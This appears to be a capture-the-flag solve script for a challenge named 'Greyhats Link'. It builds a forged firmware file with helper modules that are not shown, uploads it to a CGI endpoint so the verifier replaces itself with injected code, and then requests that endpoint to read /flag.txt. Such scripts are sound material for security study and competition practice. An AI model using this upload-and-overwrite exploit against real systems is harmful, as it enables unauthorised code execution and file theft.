#!/usr/bin/env python3
"""
Greyhats Link — solve.py
Usage: python3 solve.py <base-url>
  e.g. python3 solve.py http://<instance>.challs.nusgreyhats.org/

Steps:
  1. construct_payload.py  — find a valid (key, adjustment) pair
  2. make_fw.py            — build firmware.bin
  3. POST firmware to /cgi-bin/index.cgi — verifier overwrites itself with our CGI
  4. GET /cgi-bin/index.cgi — our injected script prints /flag.txt
"""
import sys
import os
import urllib.request
import urllib.parse

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)

import construct_payload
import make_fw


def build_firmware(path):
    construct_payload.main()
    make_fw.main_out(path)


def post_firmware(base, fw):
    boundary = "----greyhatslinkcodex"
    body = (
        f"--{boundary}\r\n"
        'Content-Disposition: form-data; name="firmware"; filename="fw.bin"\r\n'
        "Content-Type: application/octet-stream\r\n\r\n"
    ).encode() + fw + f"\r\n--{boundary}--\r\n".encode()
    req = urllib.request.Request(
        urllib.parse.urljoin(base, "/cgi-bin/index.cgi"),
        data=body,
        headers={"Content-Type": f"multipart/form-data; boundary={boundary}"},
        method="POST",
    )
    with urllib.request.urlopen(req, timeout=10) as resp:
        text = resp.read().decode("utf-8", "replace")
    if "Success!" not in text:
        raise RuntimeError("firmware was not accepted")


def fetch_flag(base):
    with urllib.request.urlopen(urllib.parse.urljoin(base, "/cgi-bin/index.cgi"), timeout=10) as resp:
        return resp.read().decode("utf-8", "replace")


def main():
    if len(sys.argv) != 2:
        raise SystemExit(f"usage: {sys.argv[0]} <base-url>")
    base = sys.argv[1].rstrip("/") + "/"
    fw_path = os.path.join(HERE, "firmware.bin")
    build_firmware(fw_path)
    fw = open(fw_path, "rb").read()
    post_firmware(base, fw)
    print(fetch_flag(base))


if __name__ == "__main__":
    main()
